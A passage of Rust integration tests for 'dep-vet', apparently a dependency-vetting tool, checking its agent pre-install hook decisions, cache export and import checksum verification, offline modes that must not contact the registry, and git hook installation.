        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["hookSpecificOutput"]["permissionDecision"], "deny");
    assert_eq!(value["hookSpecificOutput"]["hookEventName"], "PreToolUse");

    let warning = PackageFixture {
        scripts: r#"{"postinstall":"node setup.js"}"#,
        ..PackageFixture::clean("scripty")
    };
    let registry = registry_with(&[warning], None);
    let output = registry
        .command()
        .args(["hook", "codex"])
        .write_stdin(hook_input("npm i scripty"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["hookSpecificOutput"]["permissionDecision"] != "ask",
        "Codex does not support ask: {value}"
    );
    assert!(value["systemMessage"].is_string(), "{value}");
}

#[test]
fn cache_export_digest_and_import_checksum_contract() {
    let source_cache = tempfile::tempdir().unwrap();
    let bundles = tempfile::tempdir().unwrap();
    let bundle = bundles.path().join("checked.bundle.gz");

    let output = dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", source_cache.path())
        .args(["cache", "export"])
        .arg(&bundle)
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let text = String::from_utf8(output).unwrap();
    let digest: String = text
        .split("sha256: ")
        .nth(1)
        .expect("export must print sha256")
        .chars()
        .take(64)
        .collect();
    assert_eq!(digest.len(), 64, "{text}");
    let bytes = std::fs::read(&bundle).unwrap();
    use sha2::Digest as _;
    let actual: String = sha2::Sha256::digest(&bytes)
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect();
    assert_eq!(digest, actual, "printed digest must match the bundle bytes");

    let target = tempfile::tempdir().unwrap();
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target.path())
        .args(["cache", "import"])
        .arg(&bundle)
        .assert()
        .code(0)
        .stdout(predicate::str::contains(
            "producer-trusted offline evidence only",
        ))
        .stdout(predicate::str::contains("checksum not verified"));

    let target = tempfile::tempdir().unwrap();
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target.path())
        .args(["cache", "import"])
        .arg(&bundle)
        .args(["--sha256", &digest])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("checksum verified"));

    let target = tempfile::tempdir().unwrap();
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target.path())
        .args(["cache", "import"])
        .arg(&bundle)
        .args(["--sha256", &"0".repeat(64)])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("SHA-256 mismatch"));
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target.path())
        .args(["cache", "info"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("entries  0"));

    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target.path())
        .args(["cache", "import"])
        .arg(&bundle)
        .args(["--sha256", "not-a-digest"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("64 hex characters"));
}

#[test]
fn cache_export_guards_directory_destinations_and_keeps_db_healthy() {
    let cache_dir = tempfile::tempdir().unwrap();
    let bundles = tempfile::tempdir().unwrap();
    let seed = bundles.path().join("seed.bundle.gz");
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "export"])
        .arg(&seed)
        .assert()
        .code(0);
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "import"])
        .arg(&seed)
        .assert()
        .code(0);

    let destination = bundles.path().join("a-directory");
    std::fs::create_dir(&destination).unwrap();
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "export"])
        .arg(&destination)
        .assert()
        .code(3);
    assert!(destination.is_dir());
    dep_vet()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["cache", "verify"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("integrity ok"));
}

#[test]
fn imported_cache_rows_never_satisfy_online_checks() {
    let package = PackageFixture::clean("import-online-pkg");
    let source_registry = registry_with(&[package], None);
    let source_cache = tempfile::tempdir().unwrap();
    let target_cache = tempfile::tempdir().unwrap();
    let bundles = tempfile::tempdir().unwrap();
    let bundle = bundles.path().join("imported.bundle.gz");
    let work = tempfile::tempdir().unwrap();
    std::fs::write(
        work.path().join("package-lock.json"),
        lockfile_json(&[("import-online-pkg", "1.0.0")]),
    )
    .unwrap();

    source_registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", source_cache.path())
        .args(["npm", "import-online-pkg"])
        .assert()
        .code(0);
    source_registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", source_cache.path())
        .args(["cache", "export"])
        .arg(&bundle)
        .assert()
        .code(0);
    source_registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target_cache.path())
        .args(["cache", "import"])
        .arg(&bundle)
        .assert()
        .code(0);
    source_registry.requests.lock().unwrap().clear();

    source_registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target_cache.path())
        .current_dir(work.path())
        .args(["audit", "package-lock.json", "--offline"])
        .assert()
        .code(0);
    assert!(source_registry.requests().is_empty());

    let empty_registry = registry_with(&[], None);
    empty_registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", target_cache.path())
        .current_dir(work.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(3);
    assert!(
        !empty_registry.requests().is_empty(),
        "online checks must request origin data instead of trusting imported rows"
    );
}

#[test]
fn offline_commands_never_contact_the_network() {
    let package = PackageFixture::clean("offline-cmd-pkg");
    let registry = registry_with(&[package], None);
    let cache_dir = tempfile::tempdir().unwrap();
    let work = tempfile::tempdir().unwrap();
    std::fs::write(
        work.path().join("package-lock.json"),
        lockfile_json(&[("offline-cmd-pkg", "1.0.0")]),
    )
    .unwrap();

    let cases: &[(&[&str], i32)] = &[
        (&["npm", "offline-cmd-pkg", "--offline"], 3),
        (&["audit", "package-lock.json", "--offline"], 3),
        (&["outdated", "package-lock.json", "--offline"], 3),
        (
            &[
                "--offline",
                "guard",
                "--check",
                "--",
                "npm",
                "i",
                "offline-cmd-pkg",
            ],
            3,
        ),
        (&["inspect", "npm", "offline-cmd-pkg@1.0.0", "--offline"], 3),
        (
            &[
                "diff",
                "npm",
                "offline-cmd-pkg@1.0.0",
                "offline-cmd-pkg@1.0.1",
                "--offline",
            ],
            3,
        ),
        (&["fix", "package-lock.json", "--offline"], 3),
        (&["update", "--offline"], 3),
    ];
    for (args, code) in cases {
        registry.requests.lock().unwrap().clear();
        registry
            .command()
            .env_remove("DEPVET_NO_CACHE")
            .env("DEPVET_CACHE_DIR", cache_dir.path())
            .current_dir(work.path())
            .args(*args)
            .assert()
            .code(*code);
        assert!(
            registry.requests().is_empty(),
            "offline command {args:?} contacted the registry: {:?}",
            registry.requests()
        );
    }
}

#[test]
fn offline_lock_and_mcp_never_contact_the_network() {
    let package = PackageFixture::clean("offline-lock-pkg");
    let registry = registry_with(&[package], None);
    let cache_dir = tempfile::tempdir().unwrap();
    let repo = git_lock_repo(
        "package-lock.json",
        r#"{"lockfileVersion":3,"packages":{"":{"name":"app"}}}"#,
        &lockfile_json(&[("offline-lock-pkg", "1.0.0")]),
    );
    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .current_dir(repo.path())
        .args(["lock", "package-lock.json", "--base", "HEAD", "--offline"])
        .assert()
        .code(3);
    assert!(registry.requests().is_empty());

    use std::process::{Command as Process, Stdio};
    let mut child = Process::new(assert_cmd::cargo::cargo_bin("dep-vet"));
    child.args(["--offline", "mcp"]);
    MockRegistry::apply_env(&registry.base, |key, value| match value {
        Some(value) => {
            child.env(key, value);
        }
        None => {
            child.env_remove(key);
        }
    });
    child
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null());
    let mut child = child.spawn().unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let mut reader = std::io::BufReader::new(child.stdout.take().unwrap());
    mcp_initialize(&mut stdin, &mut reader);
    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_package",
        serde_json::json!({"ecosystem": "npm", "name": "offline-lock-pkg"}),
    );
    assert!(response["error"].is_object() || response["result"]["isError"] == true);
    assert!(registry.requests().is_empty());
    drop(stdin);
    let _ = child.kill();
    let _ = child.wait();
}

#[test]
fn offline_over_age_advisory_cache_is_incomplete_exit_three() {
    let package = PackageFixture::clean("offline-old-osv");
    let registry = registry_and_osv(
        &[package],
        None,
        200,
        HIGH_ADVISORY,
        Some(("GHSA-test-0001", HIGH_ADVISORY_DETAIL)),
    );
    let cache_dir = tempfile::tempdir().unwrap();
    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["npm", "offline-old-osv"])
        .assert()
        .code(2);
    let connection = rusqlite::Connection::open(cache_dir.path().join("http-cache.db")).unwrap();
    connection
        .execute(
            "UPDATE http_cache SET fetched_at = fetched_at - ?1
             WHERE key LIKE '%/v1/querybatch%' OR key LIKE '%/v1/vulns%'",
            (25 * 60 * 60,),
        )
        .unwrap();
    drop(connection);
    registry.requests.lock().unwrap().clear();
    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["npm", "offline-old-osv", "--offline"])
        .assert()
        .code(3)
        .stdout(predicate::str::contains("INCOMPLETE"));
    assert!(registry.requests().is_empty());
}

#[test]
fn workspace_incomplete_discovery_refuses_report_and_preserves_existing() {
    let root = tempfile::tempdir().unwrap();
    let mut deep = root.path().to_path_buf();
    for index in 0..70 {
        deep.push(format!("d{index}"));
    }
    std::fs::create_dir_all(&deep).unwrap();
    std::fs::write(deep.join("package-lock.json"), lockfile_json(&[])).unwrap();
    let output = root.path().join("report.json");
    std::fs::write(&output, "keep-me").unwrap();
    binary()
        .env("DEPVET_NO_CACHE", "1")
        .current_dir(root.path())
        .args(["audit", ".", "--json", "-o", "report.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("discovery is incomplete"));
    assert_eq!(std::fs::read_to_string(&output).unwrap(), "keep-me");
}

#[test]
fn workspace_exit_keeps_high_over_a_later_clean_file() {
    let registry = registry_with(
        &[
            PackageFixture::clean("expresss"),
            PackageFixture::clean("ws-clean-second"),
        ],
        None,
    );
    let directory = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(directory.path().join("a")).unwrap();
    std::fs::create_dir_all(directory.path().join("b")).unwrap();
    std::fs::write(
        directory.path().join("a/package-lock.json"),
        lockfile_json(&[("expresss", "1.0.0")]),
    )
    .unwrap();
    std::fs::write(
        directory.path().join("b/package-lock.json"),
        lockfile_json(&[("ws-clean-second", "1.0.0")]),
    )
    .unwrap();
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", ".", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["exit_code"], 2);
    assert_eq!(value["files"][0]["exit_code"], 2);
    assert_eq!(value["files"][1]["exit_code"], 0);
}

#[test]
fn offline_missing_advisory_gap_reaches_guard_outdated_workspace_and_mcp() {
    let package = PackageFixture::clean("offline-gap-surfaces");
    let registry = registry_and_osv(&[package], None, 500, "{}", None);
    let cache_dir = tempfile::tempdir().unwrap();
    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["npm", "offline-gap-surfaces"])
        .assert()
        .code(1);
    let work = tempfile::tempdir().unwrap();
    std::fs::write(
        work.path().join("package-lock.json"),
        lockfile_json(&[("offline-gap-surfaces", "1.0.0")]),
    )
    .unwrap();
    registry.requests.lock().unwrap().clear();

    for args in [
        vec![
            "--offline",
            "guard",
            "--check",
            "--json",
            "--",
            "npm",
            "i",
            "offline-gap-surfaces",
        ],
        vec!["outdated", "package-lock.json", "--offline"],
        vec!["audit", ".", "--offline"],
    ] {
        registry
            .command()
            .env_remove("DEPVET_NO_CACHE")
            .env("DEPVET_CACHE_DIR", cache_dir.path())
            .current_dir(work.path())
            .args(&args)
            .assert()
            .code(3);
    }
    assert!(registry.requests().is_empty());

    use std::process::{Command as Process, Stdio};
    let mut child = Process::new(assert_cmd::cargo::cargo_bin("dep-vet"));
    child.args(["--offline", "mcp"]);
    MockRegistry::apply_env(&registry.base, |key, value| match value {
        Some(value) => {
            child.env(key, value);
        }
        None => {
            child.env_remove(key);
        }
    });
    child
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .current_dir(work.path())
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null());
    let mut child = child.spawn().unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let mut reader = std::io::BufReader::new(child.stdout.take().unwrap());
    mcp_initialize(&mut stdin, &mut reader);
    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_package",
        serde_json::json!({"ecosystem": "npm", "name": "offline-gap-surfaces"}),
    );
    assert_eq!(
        response["result"]["structuredContent"]["exit_code"], 3,
        "{response}"
    );
    assert_eq!(response["result"]["isError"], true, "{response}");
    assert!(registry.requests().is_empty());
    drop(stdin);
    let _ = child.kill();
    let _ = child.wait();
}

#[test]
fn hook_install_git_preserves_hooks_path_whitespace_and_sets_local_config() {
    let repo = Repo::new();
    repo.git(&["config", "core.hooksPath", ".githooks "]);
    let refused = run_git_hook(repo.path(), &["hook", "install", "git", "--write"]);
    assert!(
        !refused.status.success(),
        "foreign path with trailing space must be refused"
    );
    let raw = std::process::Command::new("git")
        .current_dir(repo.path())
        .args(["config", "--get", "core.hooksPath"])
        .output()
        .unwrap();
    assert_eq!(String::from_utf8_lossy(&raw.stdout), ".githooks \n");

    let repo = Repo::new();
    let global = tempfile::tempdir().unwrap();
    let config = global.path().join("gitconfig");
    std::process::Command::new("git")
        .args([
            "config",
            "--file",
            config.to_str().unwrap(),
            "core.hooksPath",
            ".githooks",
        ])
        .status()
        .unwrap();
    let installed = std::process::Command::new(env!("CARGO_BIN_EXE_dep-vet"))
        .current_dir(repo.path())
        .env("GIT_CONFIG_GLOBAL", &config)
        .args(["hook", "install", "git", "--write"])
        .output()
        .unwrap();
    assert!(
        installed.status.success(),
        "{}",
        String::from_utf8_lossy(&installed.stderr)
    );
    assert_eq!(
        git_config(
            repo.path(),
            &["config", "--local", "--get", "core.hooksPath"]
        )
        .as_deref(),
        Some(".githooks"),
        "an inherited global hooksPath must still get a repository-local setting"
    );
}
